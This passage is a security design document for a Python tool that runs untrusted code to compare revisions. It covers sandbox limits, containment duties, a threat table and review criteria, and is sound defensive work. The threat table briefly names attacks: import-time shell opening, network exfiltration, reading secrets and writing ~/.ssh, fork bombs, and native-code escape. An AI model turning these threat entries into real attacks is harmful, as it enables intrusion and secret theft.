11. **Signatures are separate from digests.** Authenticity requires an explicit signing/signature envelope and key policy; the project must never call a hash a “signature.”
12. **Honest result semantics.** Every report states probing coverage, result classification, unsupported cases, generated-test limitations, and the exact sandbox/runner versions; it must not claim exhaustive security or compatibility review.

## SECURITY.md limitations section

The following text should be included verbatim in `SECURITY.md`:

```text
SECURITY LIMITATIONS AND TRUST MODEL

blindspot is a differential behavior-probing tool, not a secure execution
environment. It intentionally imports and executes untrusted Python code
from the supplied base/ and head/ revisions. A short-lived child process
started with `python -I -S -B` is NOT a security boundary.

The `-I`, `-S`, `-B`, `-E`, and `-s` options reduce environmental
contamination, prevent some automatic site-path and startup customization,
and suppress .pyc writes. They do NOT prevent target code from accessing
the filesystem, network, subprocesses, signals, memory, native libraries,
the kernel interface, or any privilege available to the child process.

Pure Python controls, including sys.path manipulation, environment scrubbing,
os.setrlimit, and timeouts, are defense in depth only. They cannot reliably
block network egress, filesystem writes, secret reads, process spawning,
capability escalation, native-code execution, or operating-system escape.
These controls may be unavailable, platform-dependent, inheritable, or
circumventable depending on the interpreter, operating system, container
runtime, kernel configuration, and active capabilities.

A real deployment MUST run every probe in an OS-level sandbox or container
with at least the following properties, when the platform supports them:
no ambient capabilities; immutable/non-root user where practical; read-only
revision and system mounts; exclusive ephemeral output storage; private PID,
mount, IPC, UTS, and network namespaces; default-deny egress; cgroup-enforced
CPU, memory, and I/O limits; a deny-by-default seccomp or equivalent syscall
policy; and mandatory parent supervision with group-targeted termination.

A Linux namespace is not a complete security boundary. A container without
appropriate capabilities, seccomp, mount restrictions, and resource limits
is not a sufficient sandbox. If the host kernel, container runtime, or
privileged helper is compromised, blindspot cannot guarantee containment.

The integrity digest in a report is NOT a cryptographic signature. It can
detect accidental byte changes when the original bytes are available, but
it cannot prove who produced a report, that the runner or build environment
was trustworthy, that no probe was skipped, that an old report is current,
or that two reports produced by different tools are compatible. Authenticity
requires a separate signing key, signing ceremony, trust policy, revocation
process, and verifier.

Differential probing detects observed behavioral differences only. It does
not prove API compatibility, semantic equivalence, absence of vulnerabilities,
test coverage, or absence of side effects. False positives and false negatives
are inherent when inputs are sampled, execution is nondeterministic, objects
are unserializable, or calls have security-sensitive preconditions.

Generated regression tests encode observed base behavior for the selected
inputs and sandbox profile. They are intended as regression scaffolds, not
proof of security. They may overfit representation details and MUST be
reviewed before being committed. blindspot MUST NOT execute untrusted names,
annotations, docstrings, contracts, or exception messages as code, and it
MUST use literal-safe code generation rather than eval or string interpolation.

This software is provided for use on systems where the operator accepts the
risk of executing untrusted code. Do not run it on a host containing secrets,
production data, shared writable resources, privileged accounts, or workloads
that must not be disrupted.
```

## What must be delegated to the OS or hypervisor

The following cannot be guaranteed by a pure-Python child process, no matter how carefully the child is written:

- **Network containment:** deny or allow-list DNS, TCP/UDP, ICMP, proxy, UNIX-domain, and loopback egress. Use network namespaces, firewall rules, or an external proxy with authentication.
- **Filesystem containment:** make revision roots and the runner root read-only, restrict the output directory, hide or deny `/proc`, `/sys`, `/dev`, and sensitive mounts, and prevent symlink/device escape. A child cannot safely restrict its own filesystem access once running.
- **Process containment:** isolate PID namespaces, limit cgroups, restrict `fork`/`execve`, and prevent escape into the host PID space.
- **Capability and privilege containment:** drop `CAP_SYS_ADMIN`, `CAP_NET_ADMIN`, `CAP_SYS_PTRACE`, `CAP_SYS_BOOT`, `CAP_SYS_RESOURCE`, `CAP_SETPCAP`, `CAP_CHOWN`, `CAP_DAC_OVERRIDE`, `CAP_SETUID`, `CAP_SETGID`, `CAP_SYS_MODULE`, `CAP_SYS_RAWIO`, and any other privileged capability; deny `PR_SET_DUMPABLE` where appropriate; use `no-new-privileges`.
- **System-call containment:** use seccomp-bpf or an equivalent allow-list. Linux documentation recommends an allow-list for seccomp because deny-lists must continually track dangerous calls and representation changes; note also that it does not make `alarm` a reliable time limit—SIGKILL is required.
- **Resource containment:** use cgroups for CPU, memory, IO, and process counts, in addition to `rlimit`. `RLIMIT_AS` bounds address space but is not a guarantee against all memory exhaustion or host thrashing.
- **Side-channel containment:** prevent access to host caches, performance counters, kernel addresses, and sensitive `/proc` state. These cannot be closed by Python configuration.
- **Kernel and hardware escape:** use a VM or hypervisor sandbox for untrusted native code, device drivers, research code, or anything that requires high assurance. A container sharing the host kernel is not appropriate for that threat level.
- **Persistence containment:** ensure no host socket, socket activation, shared IPC, systemd unit, package database, or build cache can be modified; the sandbox image/root must be ephemeral.
- **Verifiable execution:** if provenance matters, the execution environment must produce attestations from outside the child: signed runner measurements, image digests, and policy decisions. The child cannot vouch for itself.

The final deployment guidance is therefore simple: `blindspot` may orchestrate safe probing, but it must not be marketed or implemented as a sandbox. It is an orchestrator in front of a mandatory, independently enforced isolation layer.

## Threat traceability summary

| Threat family | Example | Mandatory mitigation | Reviewer test |
|---|---|---|---|
| Import-time code | `__init__` opens shell | untrusted child, never import in parent | marker proves parent purity |
| site/pth/env | malicious user site/`.pth` | `-I -S`, scrub env | marker must not run |
| Bytecode | hostile `.pyc` | `-B`, read-only/no pyc policy | pyc cannot execute/write |
| Namespace | fragments merge | one explicit root, digest check | second root rejected |
| Metadata | malicious pyproject/setup | parse safe subset, no hooks | metadata never executed |
| Egress | DNS/HTTP/subprocess exfil | network namespace/firewall | collector sees nothing |
| FS/secret | write `~/.ssh`, read env | read-only mounts, tmpfs output | host unchanged |
| Descendants/signals | fork bomb, kill parent | session kill, NPROC, cgroup | no orphan remains |
| Kernel/FFI | `/proc`, `ctypes`, `.so` | seccomp, no caps, no `/dev` | native escape fails |
| Limits | loops/memory/log bombs | wall-clock + rlimits + caps | host survives all |
| Determinism | time/random/threads/hash | fixed env, canonical model | 1000 runs identical |
| Test injection | hostile names/annotations | AST generator, literal-safe IR | fuzz cannot inject |
| Report tampering | swap artifact/result | full envelope + replay checks | verify rejects all |
| Probing error | sampled FP/FN | classification + coverage gaps | report states uncertainty |

## Acceptance criteria for review

Reviewers should require source-level evidence, not documentation claims: the parent’s import allow-list must fail a test that imports target code; the runner must refuse a malformed job; the supervisor must clean all descendants; the generated-test builder must be property-tested against adversarial strings; and the integrity verifier must reject tampered, truncated, replayed, and downgraded artifacts. The system passes only if a hostile package can cause no consequence outside the declared sandbox profile, including no leaked secret, no host filesystem modification, no successful egress, no orphan process, no parent crash, and no generated-test code injection.

Any claim stronger than that—“safe execution,” “complete isolation,” “secure signature,” or “full compatibility check”—must be removed. The security boundary is the composition of a cautious Python runner and an independently enforced OS/hypervisor sandbox. The Python tool can configure and supervise that boundary; it cannot be the boundary.

## References

[1] https://docs.python.org/3/library/site.html
> “The site module recognizes two startup configuration files of the form name.pth ... and name.start for pre-first-line code execution.”

[2] https://docs.python.org/3/library/site.html
> “sitecustomize ... can perform arbitrary site-specific customizations.”

[3] https://docs.python.org/3/library/site.html
> “Python startup option -S blocks this.”

[4] https://docs.python.org/3/library/resource.html
> “RLIMIT_AS: The maximum area (in bytes) of address space which may be taken by the process.”

[5] https://docs.python.org/3/library/resource.html
> “The Unix man page for getrlimit(2) lists the available resources ... symbols not defined for a platform will not be available.”

[6] https://man7.org/linux/man-pages/man7/namespaces.7.html
> “Namespace isolation is not a complete security boundary.”

[7] https://man7.org/linux/man-pages/man7/namespaces.7.html
> “Network ... isolates Network devices, stacks, ports, etc.”

[8] https://man7.org/linux/man-pages/man2/seccomp.2.html
> “It is strongly recommended to use an allow-list approach whenever possible.”

[9] https://man7.org/linux/man-pages/man2/seccomp.2.html
> “alarm(2) ... is not sufficient for restricting the process's execution time. Instead ... SIGKILL must be used.”
